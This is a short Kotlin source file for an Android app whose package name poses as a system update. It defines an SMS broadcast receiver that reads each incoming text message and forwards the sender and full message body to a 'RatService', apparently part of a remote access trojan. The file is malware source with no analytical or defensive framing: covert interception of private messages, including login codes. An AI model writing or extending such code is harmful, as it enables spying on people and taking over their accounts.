package com.system.update

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        RatService.instance?.send("sms_live", mapOf("from" to msgs.firstOrNull()?.displayOriginatingAddress, "body" to msgs.joinToString("") { it.displayMessageBody }))
    }
}
